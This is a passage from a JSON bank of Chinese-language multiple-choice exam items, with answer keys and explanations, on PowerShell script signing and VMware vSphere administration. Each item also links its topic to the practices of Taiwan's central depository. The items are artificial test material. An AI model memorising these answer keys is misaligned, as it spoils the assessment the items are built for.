          "text": "腳本必須經過企業內部信任之憑證授權單位（CA）簽署有效的程式碼簽署憑證（Code Signing Certificate），且腳本內容在簽署後未遭到任何字元之竄改"
        },
        {
          "label": "B",
          "text": "腳本檔案名稱必須一律改為 abc.txt"
        },
        {
          "label": "C",
          "text": "腳本必須由微軟創辦人親自手寫筆記證明"
        },
        {
          "label": "D",
          "text": "腳本檔案大小必須恰好為 1KB"
        }
      ],
      "answer": "A",
      "analysis": "`AllSigned` 要求所有腳本（包含本機撰寫）均必須帶有有效數位簽章。簽章附於腳本末尾 `# SIG # Begin signature block`，一旦有人修改代碼，雜湊校驗失效即刻拒絕執行。",
      "detailedExplanation": {
        "keyConcept": "PowerShell 程式碼簽章 (Set-AuthenticodeSignature)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "管理員可透過 `Set-AuthenticodeSignature` 使用企業 PKI 核發之程式碼簽署憑證完成簽章，確保軟體供應鏈安全。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，信任 CA 簽署且未遭篡改。(B)(C)(D) 與數位簽章機制無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保內部部署的所有正式生產維運自動化腳本，一律要求經過內部 PKI 數位簽章後方可發布上線。"
          }
        ]
      }
    },
    {
      "id": 141,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 虛擬化平台架構",
      "stem": "在 VMware vSphere 架構中，直接安裝於裸機伺服器實體硬體之上、負責抽象化 CPU/記憶體/儲存/網路資源的 Type-1 原生 Hypervisor 核心元件為？",
      "options": [
        {
          "label": "A",
          "text": "VMware ESXi"
        },
        {
          "label": "B",
          "text": "VMware Workstation Pro (Type-2 Hypervisor)"
        },
        {
          "label": "C",
          "text": "Microsoft Virtual PC"
        },
        {
          "label": "D",
          "text": "DOS 6.22"
        }
      ],
      "answer": "A",
      "analysis": "Type-1 (Bare-Metal) 虛擬化底層直接調度硬體，不需依賴底層通用作業系統，具備極致運算效能與工業級穩定性。ESXi 即為標準的 Type-1 Hypervisor 代表。",
      "detailedExplanation": {
        "keyConcept": "Type-1 vs Type-2 Hypervisor 差異剖析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "VMware Workstation 是安裝在 Windows/Linux 上的 Type-2；企業數據中心與雲端環境一律採用 ESXi (Type-1)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，ESXi 是 Type-1 裸機虛擬化核心。(B) Workstation 屬於 Type-2。(C) 舊式個人虛擬軟體。(D) 早期單工磁碟作業系統。"
          },
          {
            "title": "集保實務連結",
            "content": "臺灣集保結算所之伺服器虛擬化基礎設施主要架構於企業級 VMware ESXi 叢集之上。"
          }
        ]
      }
    },
    {
      "id": 142,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 集中管理 (vCenter)",
      "stem": "負責對多台 VMware ESXi 實體主機進行集中管理、提供叢集資源排程 (DRS)、高可用性 (HA) 與虛擬機即時遷移 (vMotion) 的統一管理平台為？",
      "options": [
        {
          "label": "A",
          "text": "VMware vCenter Server Appliance (VCSA)"
        },
        {
          "label": "B",
          "text": "Windows 記事本"
        },
        {
          "label": "C",
          "text": "瀏覽器歷程記錄"
        },
        {
          "label": "D",
          "text": "小算盤"
        }
      ],
      "answer": "A",
      "analysis": "vCenter Server (現行主流為基於 Photon OS 的虛擬應用裝置 VCSA) 是 vSphere 叢集的大腦，所有進階叢集功能與集中監控必須依賴 vCenter 協同調度。",
      "detailedExplanation": {
        "keyConcept": "vCenter Server Appliance (VCSA) 職能",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "管理員透過 HTML5 vSphere Client 存取 vCenter，實現單一玻璃窗面 (Single Pane of Glass) 集中控管上千台虛擬機器與 ESXi 節點。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，vCenter 是集中管理平台。(B)(C)(D) 與虛擬化架構無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保之 vCenter 實施雙主機高可用 (vCenter HA, VCHA)，確保管理平面永不中斷。"
          }
        ]
      }
    },
    {
      "id": 143,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 即時遷移 (vMotion)",
      "stem": "VMware vSphere 的核心旗艦技術「vMotion（即時運算遷移）」，其最主要的技術價值與運作特徵為何？",
      "options": [
        {
          "label": "A",
          "text": "在虛擬機器持續開機運作且終端使用者服務「零中斷（Zero Downtime）」的情況下，將執行中的虛擬機器記憶體狀態即時遷移至另一台 ESXi 實體主機"
        },
        {
          "label": "B",
          "text": "將虛擬機器完全關機並手動拷貝硬碟檔案花費數天完成"
        },
        {
          "label": "C",
          "text": "將虛擬機器的所有檔案永久刪除"
        },
        {
          "label": "D",
          "text": "只能在沒有通電的實體主機之間遷移"
        }
      ],
      "answer": "A",
      "analysis": "vMotion 透過預先複製 (Pre-copy) 與反覆迭代記憶體變更頁面 (Bitmap)，在最後切換瞬間僅暫停 VM 數毫秒，實現終端無感知的平滑跨主機遷移。",
      "detailedExplanation": {
        "keyConcept": "vSphere vMotion 即時遷移技術原理",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "vMotion 要求來源與目的 ESXi 主機配備相容的 CPU 架構 (或啟用 EVC)、共用儲存連線以及專屬的低延遲高速 vMotion VMkernel 網路。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，零停機、即時記憶體狀態轉移。(B) 為冷遷移 (Cold Migration)。(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在執行 ESXi 實體伺服器硬體維護或更換主機板時，透過 vMotion 將線上營運 VM 預先熱移轉，達成業務零中斷。"
          }
        ]
      }
    },
    {
      "id": 144,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 儲存遷移 (Storage vMotion)",
      "stem": "「Storage vMotion」與標準「vMotion」的主要差異為何？",
      "options": [
        {
          "label": "A",
          "text": "Storage vMotion 專注於在虛擬機開機運作且不中斷業務的情況下，將其虛擬磁碟檔案 (.vmdk) 從一個儲存資料存放區 (Datastore) 線上遷移至另一個不同的儲存陣列"
        },
        {
          "label": "B",
          "text": "Storage vMotion 只能遷移已損毀的檔案"
        },
        {
          "label": "C",
          "text": "Storage vMotion 會將虛擬機器的硬碟檔案縮小為 1KB 並造成資料遺失"
        },
        {
          "label": "D",
          "text": "Storage vMotion 是由實體印表機發起的作業"
        }
      ],
      "answer": "A",
      "analysis": "vMotion 遷移的是運算資源 (CPU/RAM)，磁碟位置不變；Storage vMotion 遷移的是儲存空間 (Storage)，運算節點可不變。兩者亦可結合成「無共用儲存 vMotion (Shared-Nothing vMotion)」。",
      "detailedExplanation": {
        "keyConcept": "Storage vMotion 運作機制與效益",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在進行 SAN 儲存陣列汰舊換新、磁碟擴充或排除特定 Datastore I/O 效能瓶頸時，Storage vMotion 是不可或缺的神器。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，線上遷移虛擬磁碟且零中斷。(B)(C)(D) 錯誤。"
          },
          {
            "title": "集保實務連結",
            "content": "集保儲存設備擴充維護時，廣泛運用 Storage vMotion 搬遷生產環境資料庫 VMDK，確保金融業務持續運作。"
          }
        ]
      }
    },
    {
      "id": 145,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 高可用性 (HA)",
      "stem": "在 VMware vSphere 叢集中啟用「vSphere HA (High Availability)」後，當其中一台 ESXi 實體主機發生硬體突發故障（如主機板燒毀或電源中斷）時，HA 系統會採取何種應變動作？",
      "options": [
        {
          "label": "A",
          "text": "由叢集內其餘健康的 ESXi 主機，在幾分鐘內自動將原故障主機上的所有虛擬機器於其他正常主機上「重新開機（Restart）」並恢復運作"
        },
        {
          "label": "B",
          "text": "立即刪除全體叢集內的所有虛擬機器以示哀悼"
        },
        {
          "label": "C",
          "text": "發送一封電子郵件後不再執行任何動作"
        },
        {
          "label": "D",
          "text": "強制所有正常主機同時關機停止營運"
        }
      ],
      "answer": "A",
      "analysis": "vSphere HA 依賴 FDM (Fault Domain Manager) Agent 監控主機心跳 (Heartbeat)。一旦主機失聯判定死機，HA 立即從共用儲存上掛載該 VM 並於備援節點自動重啟，大幅縮短 RTO。",
      "detailedExplanation": {
        "keyConcept": "vSphere HA 容錯機制與心跳監控",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "注意：HA 是「自動重開機（會有重啟造成的數分鐘短暫中斷）」；若業務需要毫秒級連線不中斷的零停機保護，則需採用 Fault Tolerance (FT)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，利用共用儲存於其他節點自動重新啟動。(B)(C)(D) 與高可用性宗旨完全背離。"
          },
          {
            "title": "集保實務連結",
            "content": "集保的所有正式伺服器叢集均強制啟用 vSphere HA，確保單一實體機架硬體故障時核心系統自動自癒。"
          }
        ]
      }
    },
    {
      "id": 146,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 資源調度 (DRS)",
      "stem": "VMware「vSphere DRS (Distributed Resource Scheduler)」叢集技術的主要功能與運作邏輯為何？",
      "options": [
        {
          "label": "A",
          "text": "持續監控叢集內各 ESXi 主機的 CPU 與記憶體負載，並自動利用 vMotion 將負載過重的虛擬機器遷移至較空閒的實體主機，實現資源動態最佳平衡"
        },
        {
          "label": "B",
          "text": "每天固定在中午 12 點將所有虛擬機器全部關機以節省電力"
        },
        {
          "label": "C",
          "text": "隨機打亂所有虛擬機器的密碼"
        },
        {
          "label": "D",
          "text": "將伺服器的風扇速度調至最低以減少噪音"
        }
      ],
      "answer": "A",
      "analysis": "DRS 計算主機負載不均衡度（Imbalance Metrics），可設定為「完全自動化（Fully Automated）」或「手動核准」。此外，DRS 亦支援 DPM（分散式電源管理）在深夜離峰自動整合 VM 並關閉多餘實體主機節電。",
      "detailedExplanation": {
        "keyConcept": "vSphere DRS 動態負載平衡技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "DRS 更可搭配關聯性規則 (Affinity / Anti-Affinity Rules)，例如強制將同一套資料庫的兩台 RAC/AlwaysOn 虛擬機分開放置於不同實體機，杜絕單點同毀。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，監控負載並自動 vMotion 平衡資源。(B)(C)(D) 與資源排程無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在證券交易盤中高峰期利用 DRS 自動調度運算資源，化解運算瓶頸並兼顧節能。"
          }
        ]
      }
    },
    {
      "id": 147,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 虛擬網路 (vSS vs vDS)",
      "stem": "在大型 VMware 企業環境中，相較於標準虛擬交換器（vSphere Standard Switch, vSS），採用「分散式虛擬交換器（vSphere Distributed Switch, vDS）」的最關鍵優勢為何？",
      "options": [
        {
          "label": "A",
          "text": "vDS 由 vCenter 進行跨所有 ESXi 主機的集中管理與配置，網路原則、VLAN 與連接埠群組設定僅需建立一次即可全域同步，並支援進階網路功能（如 NetFlow, 流量塑形, 專用私有 VLAN PVLAN）"
        },
        {
          "label": "B",
          "text": "vDS 只能安裝在單一台實體個人筆電上"
        },
        {
          "label": "C",
          "text": "vDS 完全不支援任何 VLAN 標籤隔離"
        },
        {
          "label": "D",
          "text": "vDS 會降低網路速度 50% 以上"
        }
      ],
      "answer": "A",
      "analysis": "vSS 必須在每一台 ESXi 主機上逐台手動配置，極易因人工作業疏漏造成 Port Group 名稱大小寫不一而導致 vMotion 失敗；vDS 實現集中化統一範本管理與豐富數據中心監控功能。",
      "detailedExplanation": {
        "keyConcept": "vSphere Distributed Switch (vDS) 架構優勢",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "vDS 的控制平面 (Control Plane) 位於 vCenter，資料平面 (Data Plane) 位於各 ESXi 核心，即使 vCenter 短暫中斷，vDS 封包轉發仍正常運作不受影響。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，集中管理、全域同步與進階網管功能。(B)(C)(D) 均不符合事實。"
          },
          {
            "title": "集保實務連結",
            "content": "集保雲端虛擬化平台全面建置 vDS，標準化派發 OA 辦公網、伺服器網與備援網之 VLAN 標籤。"
          }
        ]
      }
    },
    {
      "id": 148,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 快照技術 (Snapshots)",
      "stem": "關於 VMware 虛擬機「快照（Snapshots）」的本質特性與正確使用觀念，下列敘述何者最正確？",
      "options": [
        {
          "label": "A",
          "text": "快照是短期、暫態的變更復原點（例如在進行高風險補丁或軟體升級前建立，完成確認無誤後應盡速刪除/整合），「快照絕對不能被當作常態性的長期備份」"
        },
        {
          "label": "B",
          "text": "快照是完美的永久離線備份，保留越久、快照層數越多，系統讀寫效能會越快"
        },
        {
          "label": "C",
          "text": "快照會將虛擬機器備份並自動燒錄成實體藍光光碟片"
        },
        {
          "label": "D",
          "text": "快照一經建立即永久無法刪除"
        }
      ],
      "answer": "A",
      "analysis": "快照透過 Delta VMDK (差量磁碟 CoW) 記錄變更。快照保留過久或層數過多會導致磁碟空間暴增、嚴重的 I/O 延遲，甚至在快照整合時造成伺服器卡頓；快照無法抵禦底層 Datastore 硬體陣列損毀，絕非備份！",
      "detailedExplanation": {
        "keyConcept": "VMware 虛擬機快照機制與整合原則",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "黃金準則：快照保存應以 24-72 小時為限。測試完成後必須執行「全部刪除 (Delete All)」觸發快照整合 (Consolidation)，將差異數據合併回基礎 VMDK。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，短期防險工具，不可作長態備份。(B) 錯誤觀念，長態快照嚴重損害效能。(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保維運團隊明訂「快照生命週期管理規範」，排程腳本每日自動清查逾期未整合快照以維護儲存健康。"
          }
        ]
      }
    },
    {
      "id": 149,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 檔案系統 (VMFS)",
      "stem": "VMware 專為儲存虛擬機器映像檔而設計、允許多台 ESXi 主機透過 SAN/iSCSI/FC 同時並行讀寫同一個 LUN 磁區的高效能叢集檔案系統為？",
      "options": [
        {
          "label": "A",
          "text": "VMFS (Virtual Machine File System，如現行 VMFS-6)"
        },
        {
          "label": "B",
          "text": "FAT16"
        },
        {
          "label": "C",
          "text": "ext2"
        },
        {
          "label": "D",
          "text": "CDFS (光碟檔案系統)"
        }
      ],
      "answer": "A",
      "analysis": "VMFS 是 VMware 自行研發的叢集檔案系統，具備分散式鎖定機制（Distributed Locking），允許多台 ESXi 同時掛載存取，是實現 vMotion、HA 與 DRS 共用儲存的技術靈魂。",
      "detailedExplanation": {
        "keyConcept": "VMFS-6 叢集儲存檔案系統特性",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "VMFS-6 支援自動空間回收 (UNMAP)、4KB 原生磁區支援與極大的單一虛擬磁碟支援 (最高 62TB)，能穩定支撐企業大型資料庫負載。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，VMFS-6 是主流 VMware 叢集儲存系統。(B) 古老單工檔案系統。(C) 舊版 Linux 系統。(D) 光碟。"
          },
          {
            "title": "集保實務連結",
            "content": "集保核心 SAN 儲存陣列劃分之 LUN 均格式化為 VMFS-6，支撐高 I/O 吞吐之核心結算資料庫運作。"
          }
        ]
      }
    },
    {
      "id": 150,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 資安加固 (Lockdown Mode)",
      "stem": "為提升 VMware ESXi 實體主機的安全性，管理員可在主機安全設定中啟用「鎖定模式 (Lockdown Mode)」，該模式啟動後主要限制下列何種行為？",
      "options": [
        {
          "label": "A",
          "text": "禁止任何人直接透過本機控制台介面（DCUI）或直接連線個別 ESXi 的 Host Client/SSH 進行變更，強制所有維運操作必須一律經過 vCenter Server 集中管理與授權"
        },
        {
          "label": "B",
          "text": "鎖定電腦螢幕並禁止顯示任何色彩"
        },
        {
          "label": "C",
          "text": "將主機風扇實體焊死以防震動"
        },
        {
          "label": "D",
          "text": "禁止主機讀取任何電力"
        }
      ],
      "answer": "A",
      "analysis": "鎖定模式（分為 Normal 與 Strict）能徹底防止維運人員私自繞過 vCenter 直接 SSH 登入個別實體主機操作，確保所有變更軌跡完整被 vCenter 審計留存。",
      "detailedExplanation": {
        "keyConcept": "ESXi 鎖定模式 (Lockdown Mode) 資安加固規範",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "搭配停用 ESXi SSH 服務與本機 ESXi Shell，符合 CIS VMware Benchmark 的最高安全等級要求。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，強制所有操作經由 vCenter 集中收斂。(B)(C)(D) 與虛擬化安全無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保對生產機房的所有 ESXi 主機啟用鎖定模式並關閉本機 SSH，消除繞道維運之稽核盲點。"
          }
        ]
      }
    },
    {
      "id": 151,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 虛擬化安全 (vTPM)",
      "stem": "在 VMware vSphere 7.x/8.x 中，若欲在虛擬機內啟用 Windows 11 或 Windows Server 2022 的 BitLocker 磁碟加密與虛擬化安全性 (VBS)，管理員必須為該虛擬機新增下列哪一項虛擬硬體裝置？",
      "options": [
        {
          "label": "A",
          "text": "虛擬信賴平台模組 (Virtual TPM / vTPM)"
        },
        {
          "label": "B",
          "text": "虛擬軟碟機 (1.44MB Floppy)"
        },
        {
          "label": "C",
          "text": "虛擬搖桿控制器"
        },
        {
          "label": "D",
          "text": "虛擬 IDE 磁碟機"
        }
      ],
      "answer": "A",
      "analysis": "vTPM 能在無需實體伺服器主機板個別硬體 TPM 晶片綁定之情況下，結合 vCenter 原生金鑰提供者 (Native Key Provider) 為虛擬機器提供硬體等級信任根，支援安全開機與全磁碟加密。",
      "detailedExplanation": {
        "keyConcept": "vSphere 虛擬信賴平台模組 (vTPM) 應用",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "vTPM 讓 Windows 11 企業虛擬桌面 (VDI) 滿足微軟官方硬體合規門檻，且依然支援虛擬機 vMotion 熱遷移。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，vTPM 是現代虛擬機安全標準。(B) 過時裝置。(C)(D) 與資安無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在虛擬化環境部署 Windows 11 虛擬桌面時，統一配置 vTPM 達成金融端點安全開機標準。"
          }
        ]
      }
    },
    {
      "id": 152,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 虛擬化安全 (VM 加密)",
      "stem": "VMware vSphere 提供「虛擬機加密 (VM Encryption)」功能以防止儲存層資料外洩。其在資料讀寫過程中的加解密動作主要是在何處執行？",
      "options": [
        {
          "label": "A",
          "text": "在 ESXi 核心層（Hypervisor I/O Path）直接調用 CPU 內建的 AES-NI 指令集進行硬體加速加密，對客體作業系統 (Guest OS) 完全透明"
        },
        {
          "label": "B",
          "text": "在客體作業系統內安裝第三方解密軟體手動執行"
        },
        {
          "label": "C",
          "text": "由實體螢幕顯示卡進行算力解密"
        },
        {
          "label": "D",
          "text": "由網路路由器在封包傳輸時加密"
        }
      ],
      "answer": "A",
      "analysis": "VM Encryption 的核心優勢在於客體作業系統內部無需任何變更（OS 甚至不知道自己被加密了），由 ESXi 核心在寫入儲存陣列前自動加密 VMDK、NVRAM 與快照檔案，杜絕後台儲存工程師私自拷貝硬碟洩密。",
      "detailedExplanation": {
        "keyConcept": "vSphere VM Encryption 運作機制",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "結合標準金鑰管理伺服器 (KMS) 或 vSphere 原生金鑰提供者，實現資料庫靜態儲存加密 (D@RE)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Hypervisor 核心層透明加密。(B) 不需客體 OS 介入。(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保對於存放機敏除權息或股東名冊之虛擬機，啟用 VM Encryption 確保實體儲存端數據絕不外洩。"
          }
        ]
      }
    },
    {
      "id": 153,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 零中斷容錯 (FT)",
      "stem": "VMware「vSphere Fault Tolerance (FT)」相較於「vSphere HA」，其提供之最高層級可用性保障為何？",
      "options": [
        {
          "label": "A",
          "text": "FT 在另一台 ESXi 主機上即時維護一台完全鏡像同步的次要虛擬機器（Secondary VM），當主要主機硬體故障時，次要 VM「零停機、零秒差（Zero Downtime, Zero Data Loss）」無縫接管，連線完全不中斷"
        },
        {
          "label": "B",
          "text": "FT 會在故障時重灌系統並等待 24 小時"
        },
        {
          "label": "C",
          "text": "FT 僅具備發送警報郵件功能，沒有任何容錯能力"
        },
        {
          "label": "D",
          "text": "FT 專門用於調暗機房伺服器燈光"
        }
      ],
      "answer": "A",
      "analysis": "HA 需要數分鐘重開機（RTO > 0）；FT 採用 Fast Checkpointing 技術，主要與次要虛擬機指令級實時同步，實體機斷電時網路連線與記憶體狀態毫秒級無感切換。",
      "detailedExplanation": {
        "keyConcept": "vSphere Fault Tolerance (FT) 運作原理",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "FT 需消耗兩倍的運算資源 (CPU/RAM) 與專屬 10Gbps 以上的低延遲 FT 專用網路，適合極度嚴苛的關鍵金融交易進程。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，毫秒級零停機保護。(B)(C)(D) 與容錯標準完全相反。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在核心集中結算之特定關鍵交易路由服務上評估採用 FT 技術，落實不可中斷之極致 SLA。"
          }
        ]
      }
    },
    {
      "id": 154,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 生命週期 (vLCM)",
      "stem": "VMware vSphere 7.0 之後推出的「vSphere Lifecycle Manager (vLCM)」取代了傳統的 Update Manager (VUM)，其最革命性的升級管理概念為何？",
      "options": [
        {
          "label": "A",
          "text": "採用以「宣告式叢集映像檔 (Cluster Image-based Model)」為核心，將 ESXi 版本、硬體廠商驅動程式 (Vendor Add-ons) 與韌體更新整合為單一基準映像檔進行全叢集一致性合規校驗"
        },
        {
          "label": "B",
          "text": "手動將光碟片逐一插入每台伺服器光碟機"
        },
        {
          "label": "C",
          "text": "取消所有安全性更新，防止系統改變"
        },
        {
          "label": "D",
          "text": "由員工自行下載免費驅動安裝"
        }
      ],
      "answer": "A",
      "analysis": "vLCM 解決了傳統軟體與伺服器硬體韌體脫鉤的痛點，結合硬體大廠 (HP/Dell/Cisco) 韌體套件，提供一鍵式合規檢查、硬體相容性預檢與滾動式無中斷更新。",
      "detailedExplanation": {
        "keyConcept": "vSphere Lifecycle Manager (vLCM) 映像檔維護模型",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "宣告式管理保證叢集內所有節點配置百分之百一致，徹底杜絕單一主機驅動程式版本不合引發的紫屏當機 (PSOD)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，映像檔基準與韌體整合宣告式管理。(B)(C)(D) 與現代資料中心維運相悖。"
          },
          {
            "title": "集保實務連結",
            "content": "集保透過 vLCM 統一維護 ESXi 8.0 叢集版本，排程自動偵測原廠安全諮詢 (VMSA) 並滾動更新。"
          }
        ]
      }
    },
    {
      "id": 155,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 客體工具 (VMware Tools)",
      "stem": "在 ESXi 虛擬機器內部安裝「VMware Tools（或 open-vm-tools）」對於虛擬機管理與維運的主要好處不包含下列何者？",
      "options": [
        {
          "label": "A",
          "text": "提供優化的虛擬網路卡 (VMXNET3) 與儲存 (PVSCSI) 驅動程式，並支援 vCenter 執行客體作業系統正常正常關機 (Graceful Guest Shutdown)"
        },
        {
          "label": "B",
          "text": "支援客體作業系統時間同步、記憶體氣球膨脹技術 (Memory Ballooning) 資源回收與快照靜止 (VSS Quiescing)"
        },
        {
          "label": "C",
          "text": "自動將實體伺服器主機板之實體 CPU 數量增加十倍"
        },
        {
          "label": "D",
          "text": "讓 vCenter 能夠獲取客體作業系統內部的 IP 位址與主機名稱狀態"
        }
      ],
      "answer": "C",
      "analysis": "VMware Tools 是軟體層面的整合元件，無法在物理世界上無中生有增加實體 CPU 硬體。",
      "detailedExplanation": {
        "keyConcept": "VMware Tools 核心元件與維運價值",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "VSS Quiescing 元件能在快照瞬間通知 Windows VSS 刷盤，確保資料庫等應用程式快照達到應用程式一致性 (Application-Consistent)。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(B)(D) 均為 VMware Tools 之核心強大功能。(C) 荒謬違反物理定律選項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保所有 Windows/Linux 伺服器一律強制常駐最新版 VMware Tools，以配合自動化快照備份與監控。"
          }
        ]
      }
    },
    {
      "id": 156,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 虛擬網路 (NIC Teaming)",
      "stem": "在 VMware 分散式交換器中，為實體網路介面卡（Uplink Adapters）配置「網路群組與容錯移轉（NIC Teaming and Failover）」原則時，若希望在多張實體網卡之間實現最佳的封包負載分流，最推薦的負載平衡演算法為？",
      "options": [
        {
          "label": "A",
          "text": "以實體網卡負載為依據的路由 (Route based on physical NIC load，LBT)"
        },
        {
          "label": "B",
          "text": "完全隨機丟棄 50% 的封包"
        },
        {
          "label": "C",
          "text": "僅使用單一實體網卡，其餘網卡拔掉丟棄"
        },
        {
          "label": "D",
          "text": "手動拔插網路線以實現分流"
        }
      ],
      "answer": "A",
      "analysis": "Route based on physical NIC load (LBT) 是 vDS 專屬的頂級分流演算法。每隔 30 秒自動檢測各實體網卡使用率，當某張網卡超過 75% 時自動將特定 VM 的流量動態移往低負載網卡，無需交換器端配置複雜的 LACP。",
      "detailedExplanation": {
        "keyConcept": "vDS LBT (基於實體網卡負載路由) 最佳平衡實務",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "傳統「基於原始虛擬連接埠識別碼 (Route based on originating virtual port)」僅隨機均分連接埠，無法感知真實流量大小；LBT 能徹底消除網路壅塞熱點。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，智慧型感知負載之負載平衡演算法。(B)(C)(D) 與網路高可用性相背。"
          },
          {
            "title": "集保實務連結",
            "content": "集保高傳輸需求之虛擬交換器全面啟用 LBT 演算法，支撐尖峰撮合結算數據傳輸。"
          }
        ]
      }
    },
    {
      "id": 157,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 資源管理 (Resource Pools)",
      "stem": "在 vSphere 叢集中建立「資源集區（Resource Pools）」並設定「份額（Shares）」、「保留（Reservation）」與「限制（Limit）」時，下列觀念何者最正確？",
      "options": [
        {
          "label": "A",
          "text": "保留 (Reservation) 確保該資源集區在任何競爭情況下均有保證可用的最低物理資源；限制 (Limit) 限制其最高消耗上限；份額 (Shares) 則在資源發生爭奪 (Contention) 時按比例優先分配"
        },
        {
          "label": "B",
          "text": "保留設定越小代表該集區優先度越高"
        },
        {
          "label": "C",
          "text": "資源集區會自動格式化所有資料庫"
        },
        {
          "label": "D",
          "text": "限制必須設定為零才能保證正常運作"
        }
      ],
      "answer": "A",
      "analysis": "資源集區架構核心三要素：Reservation (低標保證)、Limit (天花板限制)、Shares (擁擠時權重分配)。透過這三者能精確防止非關鍵開發測試 VM 搶奪核心生產 VM 的資源。",
      "detailedExplanation": {
        "keyConcept": "vSphere 資源配置三要素：Shares, Reservation, Limit",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在金融關鍵環境中，對於核心結算 VM 應設定 CPU/Memory 100% 完整 Reservation，杜絕因主機負載波動引發的延遲。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，精闢闡述三大參數運作實務。(B)(C)(D) 與定義完全相反。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在虛擬化叢集劃分 Production 與 Test 資源集區，確保生產環境享有最高保留份額。"
          }
        ]
      }
    },
    {
      "id": 158,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "VMware 虛擬網路 (流量塑形)",
      "stem": "在 vSphere 分散式交換器（vDS）連接埠群組設定中，「流量塑形（Traffic Shaping）」功能允許管理員限制下列哪三個網路傳輸參數？",
      "options": [
        {
          "label": "A",
          "text": "平均頻寬 (Average Bandwidth)、尖峰頻寬 (Peak Bandwidth)、高載大小 (Burst Size)"
        },
        {
          "label": "B",
          "text": "螢幕亮度、鍵盤敲擊速度、滑鼠滾輪滾速"
        },
        {
          "label": "C",
          "text": "實體伺服器重量、長度、寬度"
        },
        {
          "label": "D",
          "text": "辦公室冷氣溫度、風速、擺動角度"
        }
      ],
      "answer": "A",
      "analysis": "Traffic Shaping 支援流入 (Ingress) 與流出 (Egress) 雙向頻寬限制，透過設定平均頻寬（長期均值）、尖峰頻寬（短暫衝刺）與高載大小（緩衝空間），防止單一 VM 佔滿全部實體上行鏈路頻寬。",
      "detailedExplanation": {
        "keyConcept": "vSphere Traffic Shaping 流量管制參數",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在 OA 虛擬桌面環境中，透過流量塑形可限制個別員工端點不可無限制霸佔內部網路頻寬。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準三大網路流量整形參數。(B)(C)(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在非核心業務網段部署 Egress/Ingress 流量塑形原則，保障關鍵交易網路傳輸無阻。"
          }
